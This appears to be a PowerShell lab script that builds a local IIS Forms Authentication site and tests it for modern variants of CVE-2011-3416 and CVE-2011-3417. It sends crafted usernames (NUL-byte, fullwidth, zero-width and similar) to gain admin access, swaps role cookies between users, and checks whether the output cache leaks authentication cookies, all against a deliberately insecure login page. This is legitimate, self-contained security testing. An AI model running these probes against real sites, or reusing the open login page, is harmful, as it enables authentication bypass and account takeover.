# Track C candidate N2 (LAB ONLY, own site, harmless markers):
# Classic-stack identity-binding siblings of CVE-2011-3416 (Forms Auth
# crafted-username / null-byte ticket truncation, MS11-100) and
# CVE-2011-3417 (Forms Auth + sliding expiry + output cache ticket
# caching, MS11-100) on current .NET Framework 4.8.1 / IIS.
# Arms:
#  A. Username canonicalization: ticket issued for variant names
#     (NUL-suffixed, case, trailing space, fullwidth, zero-width,
#     domain\alice) -> whoami identity codepoints + IsInRole(Admin)
#     + URL-authorization <allow users="alice"/> folder access.
#     Bypass = variant reaches Admin role or alice-only marker while
#     the role provider only grants Admin to exact ordinal "alice".
#  B. Output-cache identity binding: alice populates VaryByParam=none
#     cached whoami page after sliding-expiry renewal point; anonymous
#     and bob then read it. Bypass = (i) alice body marker served to
#     anon/bob, or (ii) Set-Cookie .ASPXAUTH in anon/bob response whose
#     hash equals alice's renewed ticket (CVE-2011-3417 shape).
#     Cookie values are NEVER logged, only SHA256 prefixes.
#  C. Roles-cookie binding: bob auth ticket + alice .ASPXROLES cookie
#     (cacheRolesInCookie=true). Bypass = IsInRole(Admin) true for bob.
#     Reference source shows RolePrincipal checks
#     EqualsIgnoreCase(cookieUsername, identityName), so negative is
#     expected; lab confirms on the current build.
# Controls: public page marker (positive); anon whoami must redirect
# to login with no identity marker (negative); cachedvary page
# (VaryByCustom=user) must NOT leak alice body to bob (negative);
# exact alice login must show Admin + alice-only marker (positive).
# Output: out\trackC-n2.txt
$ErrorActionPreference = 'Continue'
$OutDir = Join-Path (Get-Location) 'out'; New-Item -ItemType Directory -Force $OutDir | Out-Null
$LogFile = Join-Path $OutDir 'trackC-n2.txt'
function Log($m){ $l="[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'),$m; Write-Host $l; Add-Content $LogFile $l -Encoding utf8 }
$Root = 'C:\lab-trackC\n2-site'; $Port = 18083; $Base = "http://127.0.0.1:$Port"

function Hash12($s){
  if(-not $s){ return 'none' }
  $sha=[Security.Cryptography.SHA256]::Create()
  $h=$sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($s))
  return ([BitConverter]::ToString($h) -replace '-','').Substring(0,12)
}
# Raw request with explicit Cookie header; returns status/body/set-cookie map (values hashed by caller)
function Req($path,$cookieHeader){
  try {
    $args=@('-s','-i','--max-time','20',"$Base$path")
    if($cookieHeader){ $args=@('-s','-i','--max-time','20','-H',"Cookie: $cookieHeader","$Base$path") }
    $raw=(& curl.exe @args) -join "`n"
    $parts=$raw -split "`r?`n`r?`n",2
    $head=$parts[0]; $body=if($parts.Count -gt 1){$parts[1]}else{''}
    $status=0; if($head -match 'HTTP/[0-9.]+ (\d+)'){ $status=[int]$Matches[1] }
    $hdrs=@{}
    foreach($line in ($head -split "`r?`n")){
      if($line -match '^([^:]+):\s*(.*)$'){ $k=$Matches[1]; $v=$Matches[2]
        if($hdrs.ContainsKey($k)){ $hdrs[$k]=$hdrs[$k]+", "+$v } else { $hdrs[$k]=$v } }
    }
    return @{Status=$status; Body=$body; Headers=$hdrs}
  } catch { return @{Status='EXC'; Body=$_.Exception.Message; Headers=@{}} }
}
function Get-CookieVal($resp,$name){
  $sc=$resp.Headers['Set-Cookie']; if(-not $sc){ return $null }
  foreach($part in ($sc -split ', (?=[^;,]+=)')){
    if($part -match ("^\s*"+[regex]::Escape($name)+"=([^;]*)")){ return $Matches[1] }
  }
  return $null
}
function Login($userEnc){
  $r=Req "/login.aspx?u=$userEnc" $null
  $auth=Get-CookieVal $r '.ASPXAUTH'
  return @{Resp=$r; Auth=$auth; Cookie=if($auth){".ASPXAUTH=$auth"}else{$null}}
}

try {
  Log '=== TrackC N2 identity-binding siblings (Forms Auth canonicalization + output cache + roles cookie) ==='
  $cv = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
  Log "OS build: $($cv.CurrentBuild).$($cv.UBR)"
  $dll='C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll'
  if(Test-Path $dll){ Log "SystemWebDllFileVersion: $((Get-Item $dll).VersionInfo.FileVersion)" }
  $features = @('IIS-WebServerRole','IIS-WebServer','IIS-CommonHttpFeatures','IIS-StaticContent','IIS-DefaultDocument','IIS-HttpErrors','IIS-RequestFiltering','IIS-NetFxExtensibility45','IIS-ISAPIExtensions','IIS-ISAPIFilter','IIS-ASPNET45','IIS-ApplicationDevelopment','IIS-Security','IIS-URLAuthorization')
  foreach($f in $features){ try{ Enable-WindowsOptionalFeature -Online -FeatureName $f -All -NoRestart -ErrorAction Stop | Out-Null }catch{ Log "feature FAILED $f" } }
  if((Get-Service W3SVC).Status -ne 'Running'){ Start-Service W3SVC }
  Import-Module WebAdministration
  if(Get-Website -Name 'trackC-n2' -ErrorAction SilentlyContinue){ Remove-Website -Name 'trackC-n2' }
  if(Test-Path $Root){ Remove-Item $Root -Recurse -Force }
  New-Item -ItemType Directory -Force $Root,(Join-Path $Root 'App_Code'),(Join-Path $Root 'aliceonly') | Out-Null
  & icacls $Root /grant 'IIS_IUSRS:(OI)(CI)RX' /T | Out-Null

  # timeout=2min + slidingExpiration: renewal fires after >1min (Arm B)
  Set-Content (Join-Path $Root 'web.config') @"
<?xml version="1.0"?><configuration><system.web>
<compilation debug="true" targetFramework="4.8" /><httpRuntime targetFramework="4.8" />
<authentication mode="Forms"><forms loginUrl="~/login.aspx" timeout="2" slidingExpiration="true" /></authentication>
<authorization><deny users="?" /></authorization>
<roleManager enabled="true" cacheRolesInCookie="true" defaultProvider="LabRoles">
  <providers><clear /><add name="LabRoles" type="LabRoleProvider" /></providers>
</roleManager>
</system.web>
<location path="public.aspx"><system.web><authorization><allow users="*" /></authorization></system.web></location>
<location path="login.aspx"><system.web><authorization><allow users="*" /></authorization></system.web></location>
</configuration>
"@ -Encoding ascii
  Set-Content (Join-Path $Root 'aliceonly\web.config') @"
<?xml version="1.0"?><configuration><system.web>
<authorization><allow users="alice" /><deny users="*" /></authorization>
</system.web></configuration>
"@ -Encoding ascii

  # Role provider: Admin ONLY for exact ordinal "alice", User for "bob"
  Set-Content (Join-Path $Root 'App_Code\LabRoleProvider.cs') @'
using System; using System.Web.Security;
public class LabRoleProvider : RoleProvider {
  public override string[] GetRolesForUser(string username){
    if (username == "alice") return new[]{"Admin"};
    if (username == "bob") return new[]{"User"};
    return new string[0];
  }
  public override bool IsUserInRole(string username,string roleName){
    foreach(var r in GetRolesForUser(username)) if(r==roleName) return true; return false;
  }
  public override string ApplicationName { get{return "/";} set{} }
  public override void AddUsersToRoles(string[] u,string[] r){throw new NotImplementedException();}
  public override void CreateRole(string r){throw new NotImplementedException();}
  public override bool DeleteRole(string r,bool b){throw new NotImplementedException();}
  public override string[] FindUsersInRole(string r,string u){throw new NotImplementedException();}
  public override string[] GetAllRoles(){return new[]{"Admin","User"};}
  public override string[] GetUsersInRole(string r){throw new NotImplementedException();}
  public override void RemoveUsersFromRoles(string[] u,string[] r){throw new NotImplementedException();}
  public override bool RoleExists(string r){return r=="Admin"||r=="User";}
}
'@ -Encoding ascii

  Set-Content (Join-Path $Root 'Global.asax') @'
<%@ Application Language="C#" %>
<script runat="server">
public override string GetVaryByCustomString(HttpContext context, string custom){
  if(custom=="user") return context.User.Identity.IsAuthenticated ? context.User.Identity.Name : "anon";
  return base.GetVaryByCustomString(context, custom);
}
</script>
'@ -Encoding ascii
  Set-Content (Join-Path $Root 'public.aspx') 'TRACKC_N2_PUBLIC' -Encoding ascii
  # Lab login: issues ticket for whatever username is supplied (simulates
  # registration auto-login, the CVE-2011-3416 precondition). LAB ONLY.
  Set-Content (Join-Path $Root 'login.aspx') @'
<%@ Page Language="C#" %><% var u=Request.QueryString["u"]; if(u!=null){ System.Web.Security.FormsAuthentication.SetAuthCookie(u,false); Response.Write("TRACKC_N2_LOGIN_ISSUED len="+u.Length); } else Response.Write("TRACKC_N2_LOGIN_FORM"); %>
'@ -Encoding ascii
  $whoami = @'
<%@ Page Language="C#" %><%
  var id=User.Identity; var name=id.Name ?? "";
  var sb=new System.Text.StringBuilder();
  foreach(char c in name) sb.Append(((int)c).ToString("X4")).Append(" ");
  Response.Write("TRACKC_N2_WHOAMI auth="+id.IsAuthenticated+" name=["+Server.HtmlEncode(name)+"] len="+name.Length+" codepoints="+sb.ToString().Trim()+" admin="+User.IsInRole("Admin")+" user="+User.IsInRole("User"));
%>
'@
  Set-Content (Join-Path $Root 'whoami.aspx') $whoami -Encoding ascii
  Set-Content (Join-Path $Root 'aliceonly\default.aspx') 'TRACKC_N2_ALICEONLY_MARKER' -Encoding ascii
  $cachedBody = '<%@ Page Language="C#" %><% Response.Write("TRACKC_N2_CACHED user=["+Server.HtmlEncode(User.Identity.Name)+"] admin="+User.IsInRole("Admin")+" stamp="+Guid.NewGuid().ToString("N")); %>'
  Set-Content (Join-Path $Root 'cached.aspx') ("<%@ OutputCache Duration=`"120`" VaryByParam=`"none`" %>`n"+$cachedBody) -Encoding ascii
  Set-Content (Join-Path $Root 'cachedvary.aspx') ("<%@ OutputCache Duration=`"120`" VaryByParam=`"none`" VaryByCustom=`"user`" %>`n"+$cachedBody) -Encoding ascii

  New-Website -Name 'trackC-n2' -PhysicalPath $Root -Port $Port -Force | Out-Null
  Start-Sleep 3

  Log '--- controls ---'
  $r=Req '/public.aspx' $null; Log "public anon: status=$($r.Status) marker=$($r.Body -match 'TRACKC_N2_PUBLIC')"
  $r=Req '/whoami.aspx' $null; Log "whoami anon (negative): status=$($r.Status) whoamiMarker=$($r.Body -match 'TRACKC_N2_WHOAMI') location=$($r.Headers['Location'])"
  $alice=Login 'alice'; Log "alice login: status=$($alice.Resp.Status) authCookieHash=$(Hash12 $alice.Auth)"
  $r=Req '/whoami.aspx' $alice.Cookie; Log "alice whoami (positive): status=$($r.Status) $($r.Body.Trim())"
  $aliceRoles=Get-CookieVal $r '.ASPXROLES'; Log "alice roles cookie present=$([bool]$aliceRoles) hash=$(Hash12 $aliceRoles)"
  $r=Req '/aliceonly/default.aspx' $alice.Cookie; Log "alice aliceonly (positive): status=$($r.Status) marker=$($r.Body -match 'TRACKC_N2_ALICEONLY_MARKER')"
  $bob=Login 'bob'
  $r=Req '/whoami.aspx' $bob.Cookie; Log "bob whoami: status=$($r.Status) $($r.Body.Trim())"
  $r=Req '/aliceonly/default.aspx' $bob.Cookie; Log "bob aliceonly (negative): status=$($r.Status) marker=$($r.Body -match 'TRACKC_N2_ALICEONLY_MARKER')"

  Log '--- Arm A: username canonicalization variants ---'
  $variants = @(
    @{Label='alice%00attacker (NUL, CVE-2011-3416 shape)'; Enc='alice%00attacker'},
    @{Label='ALICE (case)'; Enc='ALICE'},
    @{Label='alice%20 (trailing space)'; Enc='alice%20'},
    @{Label='%20alice (leading space)'; Enc='%20alice'},
    @{Label='alice%09 (trailing tab)'; Enc='alice%09'},
    @{Label='fullwidth alice'; Enc='%EF%BD%81%EF%BD%8C%EF%BD%89%EF%BD%83%EF%BD%85'},
    @{Label='alice+zero-width-space'; Enc='alice%E2%80%8B'},
    @{Label='DOMAIN\alice'; Enc='DOMAIN%5Calice'},
    @{Label='alice%00 (trailing NUL)'; Enc='alice%00'}
  )
  foreach($v in $variants){
    $l=Login $v.Enc
    $w=Req '/whoami.aspx' $l.Cookie
    $a=Req '/aliceonly/default.aspx' $l.Cookie
    Log ("variant {0}: loginStatus={1} whoamiStatus={2} [{3}] aliceonlyStatus={4} aliceonlyMarker={5}" -f $v.Label,$l.Resp.Status,$w.Status,$w.Body.Trim(),$a.Status,($a.Body -match 'TRACKC_N2_ALICEONLY_MARKER'))
  }

  Log '--- Arm C: roles-cookie swap (bob auth + alice roles cookie) ---'
  if($aliceRoles -and $bob.Auth){
    $r=Req '/whoami.aspx' ".ASPXAUTH=$($bob.Auth); .ASPXROLES=$aliceRoles"
    Log "bob+aliceRoles whoami: status=$($r.Status) $($r.Body.Trim())"
  } else { Log 'Arm C skipped: roles cookie not captured' }

  Log '--- Arm B: output cache identity binding + sliding renewal ---'
  Log 'waiting 70s to pass sliding-expiry renewal point (timeout=2min)...'
  Start-Sleep 70
  $rA=Req '/cached.aspx' $alice.Cookie
  $renewed=Get-CookieVal $rA '.ASPXAUTH'
  Log "alice cached populate: status=$($rA.Status) body=[$($rA.Body.Trim())] renewedCookiePresent=$([bool]$renewed) renewedHash=$(Hash12 $renewed) origHash=$(Hash12 $alice.Auth)"
  $rAnon=Req '/cached.aspx' $null
  $anonCookie=Get-CookieVal $rAnon '.ASPXAUTH'
  Log "anon cached read: status=$($rAnon.Status) body=[$($rAnon.Body.Trim())] setAuthCookieHash=$(Hash12 $anonCookie) matchesAliceRenewed=$($anonCookie -and $renewed -and $anonCookie -eq $renewed)"
  $rBob=Req '/cached.aspx' $bob.Cookie
  $bobCookie=Get-CookieVal $rBob '.ASPXAUTH'
  Log "bob cached read: status=$($rBob.Status) body=[$($rBob.Body.Trim())] setAuthCookieHash=$(Hash12 $bobCookie) matchesAliceRenewed=$($bobCookie -and $renewed -and $bobCookie -eq $renewed)"
  # Negative control: VaryByCustom=user must separate identities
  $rA2=Req '/cachedvary.aspx' $alice.Cookie
  $rB2=Req '/cachedvary.aspx' $bob.Cookie
  Log "cachedvary alice: [$($rA2.Body.Trim())]"
  Log "cachedvary bob (negative control): [$($rB2.Body.Trim())]"

  Log 'Interpretation: Arm A bypass = variant admin=true or aliceonlyMarker=true with non-exact name. Arm B bypass = alice body served to anon/bob, or matchesAliceRenewed=true. Arm C bypass = bob admin=true. Body-only cross-user cache serving without cookie leak = documented VaryByCustom developer responsibility, record but do not over-claim; cookie leak or anon access = escalate to coordinator.'
} catch {
  Log "EXCEPTION: $($_.Exception.Message)"
} finally {
  # Leave site in place for coordinator inspection; remove with:
  # Remove-Website trackC-n2; Remove-Item C:\lab-trackC\n2-site -Recurse
}
